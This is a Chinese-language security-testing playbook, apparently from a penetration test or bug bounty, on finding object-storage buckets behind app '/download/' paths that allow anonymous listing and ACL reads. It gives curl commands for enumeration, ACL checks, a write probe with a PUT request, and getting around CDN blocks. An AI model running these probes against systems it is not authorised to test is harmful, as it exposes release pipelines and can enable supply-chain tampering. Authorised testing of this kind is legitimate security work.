# S3 下载子域 /download/ 匿名 ListBucket + 桶 ACL 只读暴露

## 0) 前置条件
- 仅需目标 443 可达；**零 Cookie / 零 Authorization / 零 AK-SK / 无签名 URL**。
- 本地或平台有代理时一律直连：`curl --noproxy '*'`；python 用 `requests(trust_env=False)` 或 `ProxyHandler({})`。
  走代理最常见后果：200 → 403/502/000，或 XML 被中间层改写 → 误判「无漏洞」。
- 入口特征：App 分发子域下的 `/download/`（也常见 `/apk/`、`/pkg/`、`/static/`、`/update/`）被配置成对象存储桶根
  （自定义域 CNAME 到桶，或 nginx 反代剥离前缀转发到桶根）。
  快速认型：`/download/` 响应头出现 `X-Amz-Bucket-Region` / `Server: AmazonS3` / `Server: cloudflare`，或 body 直接是 `<ListBucketResult>`。

## 1) 主判据：匿名列举
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -D - -A "$UA" 'https://<HOST>/download/'
```
成立条件（缺一不算）：
- HTTP 200
- `Content-Type: application/xml`
- body 含 `<ListBucketResult><Name>...</Name>`（`<Name>` 即真实桶名）
- 响应头 `X-Amz-Bucket-Region: <region>`（区域确定，便于后续直接打 S3 原生端点）
- `IsTruncated=true` 时用 `continuation-token=`（ListObjectsV2）或 `marker=`（v1）翻页

## 2) 前缀定向枚举（免全量翻页）
```bash
curl -sS --noproxy '*' 'https://<HOST>/download/?prefix=krn&max-keys=100'
# 典型命中：热更分块 krn-prod-<uuid>-<md5>.zip + 同名 .json 清单
curl -sS --noproxy '*' 'https://<HOST>/download/?prefix=<包名前缀>&max-keys=100'
```
prefix 可逐个试：包名首字母、版本号、`prod/`、`staging/`、`krn`、`hotfix/`、`hashtable`、`manifest`。
取到的是 **键名清单**（版本号/构建时间/gitSha/envType 常内嵌在文件名与清单里）。

## 3) 桶 ACL：确认授权模型
```bash
curl -sS --noproxy '*' 'https://<HOST>/download/?acl'
```
- 200 + `<AccessControlPolicy>` = 匿名可读桶 ACL（本身即信息泄露：Owner Canonical ID、授权项）
- `AllUsers` 下出现 `READ` / `READ_ACP` 且**没有** `WRITE` / `WRITE_ACP` → 只读发布面
- 若出现 `WRITE` → 立即转 file-upload 类，按写入面处理（并做无害探测 + 回滚）

## 4) 写面判定（1 次最小无害探测，禁止破坏性写）
```bash
TS=$(date -u +%Y%m%dT%H%M%SZ)
curl -sS --noproxy '*' -D - -X PUT -H 'Content-Type: text/plain' \
     --data "qa-probe-$TS" "https://<HOST>/download/qa_probe_$TS/probe.txt"
# 期望：403 <Error><Code>AccessDenied</Code>
curl -sS --noproxy '*' -D - "https://<HOST>/download/qa_probe_$TS/probe.txt"
# 期望：404 <Error><Code>NoSuchKey</Code></Error> → 证明写入未落库、零副作用
```
- PUT 200 → 升级为匿名写（供应链投毒/CDN 资源替换），立刻 `DELETE` 回滚并核对 KeyCount。
- 探针内容不要放脚本/HTML，避免被当作真实投毒。

## 5) 多前门核对（同一桶常挂多个域名）
```bash
for h in <HOST-A> <HOST-B> <HOST-C>; do
  curl -sS --noproxy '*' -o /tmp/b_$h.xml -w "$h %{http_code} %{size_download}\n" "https://$h/download/"
done
# 比 <Name>、X-Amz-Bucket-Region、响应体字节长度；完全一致即同一后端桶
```
别只看 200：不同域名可能一个走 CDN、一个走源站 nginx，但回同一份 ListBucketResult 即同桶。
某台被 Cloudflare 规则 403 时，换镜像域或源站 IP 直连复核，不要据此判死。

## 6) 负控（必做）
```bash
curl -sS --noproxy '*' 'https://<HOST>/download/?prefix=zz-negctl-<random>'
# 期望：200 空 <ListBucketResult>（桶存在但无该前缀）
curl -sS --noproxy '*' 'https://<random-bucket>.s3.amazonaws.com/?list-type=2'
# 期望：404 NoSuchBucket → 排除通配桶/蜜罐/代理拦截页
```

## 7) 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 403 / 502 / 000 | 走了本地或平台代理 → `--noproxy '*'` / `trust_env=False` 复测 |
| 200 但是 HTML 首页 | 打到了 SPA 根，不是桶挂载点 → 必须打 `/download/` 这类前缀 |
| 403 但 body 是 `<Code>NoSuchBucket</Code>` | 桶名/前缀猜错，不是「无漏洞」 |
| 403 `<Code>AccessDenied</Code>` 且无 XML 命名空间 | 桶策略关闭匿名 ListBucket；改用已知对象键直接 GET，或 `?acl` 单独试 |
| `/download/` 被反代剥离前缀 | 改打 `https://<bucket>.s3.<region>.amazonaws.com/?list-type=2` |
| Cloudflare 挑战页 | 换镜像域 / 源站 IP 直连（保留 Host/SNI） |
| XML 被截断 | 加大 max-keys 或翻页；检查代理是否改写 `Content-Length` |

## 8) 影响面与定级写法
- 桶内对象（APK 安装包、热更 zip、构建哈希清单）**本就是分发给客户端的制品**，单独不构成高危。
- 定级依据应是：**全量对象清单 + 桶 ACL + 构建元数据（gitSha / buildTime / envType / 版本号序列）非预期暴露**，
  泄露了发布流水线结构与历史版本面；并为后续「凭据泄露 → 定向写桶」场景提供目标桶（桶名/区域已确定）。
- 写面封闭时**不要**写成「供应链投毒」，也不要把读取单个公开 APK 写成高危下载漏洞。